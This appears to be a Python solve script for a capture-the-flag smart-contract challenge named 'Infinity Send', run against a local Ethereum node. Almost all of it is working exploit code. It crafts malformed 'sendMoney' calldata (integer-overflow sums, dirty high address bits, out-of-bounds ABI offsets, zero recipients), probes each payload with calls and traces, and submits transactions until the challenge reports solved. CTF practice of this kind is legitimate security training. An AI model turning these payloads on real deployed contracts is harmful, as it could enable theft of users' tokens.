#!/usr/bin/env python3
"""
Infinity Send solve script.

Run:
    python3 solve.py
    CTF_PLAYER_PRIVATE_KEY=0x... python3 solve.py
    python3 solve.py <rpc_url> <private_key> <challenge_address>
"""

import os
import sys
from web3 import Web3
from web3.exceptions import ContractLogicError


RPC_URL = "http://localhost:8545"
CHALLENGE_ADDR = "0x852eAD76B679AAf5A7bBEb8f5c442BE0367B3ac8"
MONEY_MOVES_ADDR = "0x6b28050C71313e4Cce8886EBEE6946B4CA0F0b9A"
PRIVATE_KEY_ENV_VAR = "CTF_PLAYER_PRIVATE_KEY"
RPC_URL_ENV_VAR = "CTF_RPC_URL"

SEND_MONEY_SELECTOR = bytes.fromhex("a0b37b73")
OUT_OF_BOUNDS_RECIP_OFFSET = 0x1000
OUT_OF_BOUNDS_AMT_OFFSET = 0x2000
DIRTY_HIGH_BITS_MASK = 1 << 255
ZERO_ADDRESS = "0x0000000000000000000000000000000000000000"
MAX_UINT256 = (1 << 256) - 1


CHALLENGE_ABI = [
    {
        "name": "TOKEN",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "isSolved",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bool"}],
    },
    {
        "name": "sendMoney",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [{"name": "data", "type": "bytes"}],
        "outputs": [],
    },
    {
        "name": "validateCalldata",
        "type": "function",
        "stateMutability": "view",
        "inputs": [{"name": "data", "type": "bytes"}],
        "outputs": [{"type": "bool"}],
    },
]


def u256(value: int) -> bytes:
    return int(value).to_bytes(32, byteorder="big")


def addr_word(addr: str) -> bytes:
    return bytes.fromhex(addr[2:]).rjust(32, b"\x00")


def word(value: int) -> bytes:
    return int(value).to_bytes(32, byteorder="big")


def build_malformed_payload(token_addr: str) -> bytes:
    return b"".join(
        [
            SEND_MONEY_SELECTOR,
            addr_word(token_addr),
            u256(OUT_OF_BOUNDS_RECIP_OFFSET),
            u256(OUT_OF_BOUNDS_AMT_OFFSET),
            u256(0),
        ]
    )


def build_standard_payload(
    token_addr: str, recipient_words: list[int], amounts: list[int], total_amount: int
) -> bytes:
    if len(recipient_words) != len(amounts):
        raise ValueError("recipient_words and amounts length mismatch")

    recip_tail = word(len(recipient_words)) + b"".join(word(x) for x in recipient_words)
    amt_tail = word(len(amounts)) + b"".join(word(x) for x in amounts)

    recip_offset = 0x80
    amt_offset = 0x80 + len(recip_tail)

    return b"".join(
        [
            SEND_MONEY_SELECTOR,
            addr_word(token_addr),
            word(recip_offset),
            word(amt_offset),
            word(total_amount),
            recip_tail,
            amt_tail,
        ]
    )


def build_dirty_recipient_payload(
    token_addr: str, recipient_addr: str, amount: int = 0, total_amount: int = 0
) -> bytes:
    dirty_recipient = DIRTY_HIGH_BITS_MASK | int(recipient_addr, 16)
    return build_standard_payload(token_addr, [dirty_recipient], [amount], total_amount)


def build_dirty_token_payload(token_addr: str) -> bytes:
    dirty_token = (DIRTY_HIGH_BITS_MASK | int(token_addr, 16)).to_bytes(32, byteorder="big")
    recip_tail = word(0)
    amt_tail = word(0)
    recip_offset = 0x80
    amt_offset = 0x80 + len(recip_tail)
    return b"".join(
        [
            SEND_MONEY_SELECTOR,
            dirty_token,
            word(recip_offset),
            word(amt_offset),
            word(0),
            recip_tail,
            amt_tail,
        ]
    )


def build_zero_recipient_payload(token_addr: str, amount: int = 0) -> bytes:
    return build_standard_payload(
        token_addr,
        [int(ZERO_ADDRESS, 16)],
        [amount],
        amount,
    )


def build_overflow_sum_payload(token_addr: str, recipient_addr: str) -> bytes:
    return build_standard_payload(
        token_addr,
        [int(recipient_addr, 16), int(recipient_addr, 16)],
        [MAX_UINT256, 1],
        0,
    )


def build_overflow_sum_payload_alt(token_addr: str, recipient_addr: str) -> bytes:
    return build_standard_payload(
        token_addr,
        [int(recipient_addr, 16), int(recipient_addr, 16), int(recipient_addr, 16)],
        [MAX_UINT256, 1000 * 10**18, 1],
        1000 * 10**18,
    )


def send_tx(w3: Web3, account, fn):
    latest_block = w3.eth.get_block("latest")
    base_fee = latest_block.get("baseFeePerGas")
    nonce = w3.eth.get_transaction_count(account.address)

    tx = {
        "from": account.address,
        "nonce": nonce,
        "value": 0,
        "chainId": w3.eth.chain_id,
    }

    if base_fee is None:
        tx["gasPrice"] = w3.eth.gas_price
    else:
        priority_fee = w3.eth.max_priority_fee
        tx["maxPriorityFeePerGas"] = priority_fee
        tx["maxFeePerGas"] = (2 * base_fee) + priority_fee

    gas_estimate = fn.estimate_gas({"from": account.address, "value": 0})
    tx["gas"] = max(1_500_000, int(gas_estimate * 2))

    tx = fn.build_transaction(tx)
    signed = account.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    if receipt.status != 1:
        raise RuntimeError(f"transaction reverted: {tx_hash.hex()}")
    return tx_hash.hex(), receipt, gas_estimate


def try_eth_call(w3: Web3, account, challenge, payload: bytes):
    try:
        challenge.functions.sendMoney(payload).call({"from": account.address})
        return {"ok": True, "error": None}
    except ContractLogicError as exc:
        return {"ok": False, "error": repr(exc)}
    except Exception as exc:
        return {"ok": False, "error": repr(exc)}


def try_debug_trace_call(w3: Web3, account, challenge, payload: bytes):
    try:
        data = challenge.encode_abi("sendMoney", args=[payload])
        trace = w3.provider.make_request(
            "debug_traceCall",
            [
                {
                    "from": account.address,
                    "to": challenge.address,
                    "data": data,
                    "value": hex(0),
                },
                "latest",
                {"tracer": "callTracer"},
            ],
        )
        return trace
    except Exception as exc:
        return {"error": repr(exc)}


def print_trace_summary(trace_obj, challenge_addr: str, depth=0):
    if not isinstance(trace_obj, dict):
        return

    if "result" in trace_obj and isinstance(trace_obj["result"], dict):
        print_trace_summary(trace_obj["result"], challenge_addr, depth)
        return

    prefix = "  " * depth
    to_addr = trace_obj.get("to", "")
    call_type = trace_obj.get("type", "")
    error = trace_obj.get("error")
    reverted = " REVERT" if error else ""
    marker = ""
    if isinstance(to_addr, str):
        if to_addr.lower() == challenge_addr.lower():
            marker = " [Challenge]"
        elif to_addr.lower() == MONEY_MOVES_ADDR.lower():
            marker = " [MoneyMoves]"
    print(f"{prefix}- {call_type} {to_addr}{marker}{reverted}")
    if error:
        print(f"{prefix}  error: {error}")
    for subcall in trace_obj.get("calls", []) or []:
        print_trace_summary(subcall, challenge_addr, depth + 1)


def main():
    if len(sys.argv) == 1:
        rpc_url = os.environ.get(RPC_URL_ENV_VAR, RPC_URL)
        challenge_addr = CHALLENGE_ADDR
        private_key = os.environ.get(PRIVATE_KEY_ENV_VAR)
    elif len(sys.argv) == 4:
        rpc_url, private_key, challenge_addr = sys.argv[1], sys.argv[2], sys.argv[3]
    else:
        print(
            f"{__doc__}\nEnvironment:\n"
            f"  {PRIVATE_KEY_ENV_VAR}=0x...  # required when private_key is omitted\n"
            f"  {RPC_URL_ENV_VAR}=http://... # optional override for the default RPC placeholder"
        )
        raise SystemExit(1)

    if not private_key:
        raise SystemExit(f"missing private key: set {PRIVATE_KEY_ENV_VAR} or pass it as an argument")

    w3 = Web3(Web3.HTTPProvider(rpc_url))
    assert w3.is_connected(), f"Cannot connect to RPC: {rpc_url}"

    account = w3.eth.account.from_key(private_key)
    challenge = w3.eth.contract(
        address=w3.to_checksum_address(challenge_addr), abi=CHALLENGE_ABI
    )

    token_addr = challenge.functions.TOKEN().call()
    solved_before = challenge.functions.isSolved().call()

    candidate_payloads = [
        (
            "overflow sum: [MAX_UINT256, 1] -> total 0",
            build_overflow_sum_payload(token_addr, account.address),
        ),
        (
            "overflow sum: [MAX_UINT256, 1000e18, 1] -> total 1000e18",
            build_overflow_sum_payload_alt(token_addr, account.address),
        ),
        (
            "zero recipient, amount=0",
            build_zero_recipient_payload(token_addr, amount=0),
        ),
        (
            "zero recipient, amount=1",
            build_zero_recipient_payload(token_addr, amount=1),
        ),
        (
            "dirty recipient address, amount=0",
            build_dirty_recipient_payload(token_addr, account.address, amount=0, total_amount=0),
        ),
        (
            "dirty recipient address, amount=1",
            build_dirty_recipient_payload(token_addr, account.address, amount=1, total_amount=1),
        ),
        (
            "out-of-bounds offsets",
            build_malformed_payload(token_addr),
        ),
        (
            "dirty token address",
            build_dirty_token_payload(token_addr),
        ),
    ]

    print(f"[*] Chain ID        : {w3.eth.chain_id}")
    print(f"[*] Player          : {account.address}")
    print(f"[*] Challenge       : {challenge.address}")
    print(f"[*] Token           : {token_addr}")
    print(f"[*] isSolved before : {solved_before}")

    if solved_before:
        print("[+] Challenge already solved")
        return

    for idx, (label, payload) in enumerate(candidate_payloads, start=1):
        valid = challenge.functions.validateCalldata(payload).call()
        call_result = try_eth_call(w3, account, challenge, payload)
        trace = try_debug_trace_call(w3, account, challenge, payload)
        print(f"\n[*] Attempt {idx}: {label}")
        print(f"[*] Payload length  : {len(payload)} bytes")
        print(f"[*] Payload hex     : 0x{payload.hex()}")
        print(f"[*] validateCalldata: {valid}")
        print(f"[*] eth_call ok     : {call_result['ok']}")
        if call_result["error"] is not None:
            print(f"[*] eth_call error  : {call_result['error']}")
        if isinstance(trace, dict) and ("result" in trace or "error" in trace):
            print("[*] debug trace:")
            print_trace_summary(trace, challenge.address)
            if "error" in trace and not isinstance(trace.get("result"), dict):
                print(f"  trace error: {trace['error']}")

        if not valid:
            print("[-] Skipping invalid payload")
            continue

        try:
            tx_hash, receipt, gas_estimate = send_tx(
                w3, account, challenge.functions.sendMoney(payload)
            )
            solved_after = challenge.functions.isSolved().call()
            print(f"[*] Tx hash         : {tx_hash}")
            print(f"[*] Gas estimate    : {gas_estimate}")
            print(f"[*] Gas used        : {receipt.gasUsed}")
            print(f"[*] Receipt status  : {receipt.status}")
            print(f"[*] isSolved after  : {solved_after}")
            if solved_after:
                print("[+] Challenge solved")
                return
        except Exception as exc:
            print(f"[-] Attempt reverted: {exc}")

    print("\n[-] Challenge not solved")


if __name__ == "__main__":
    main()
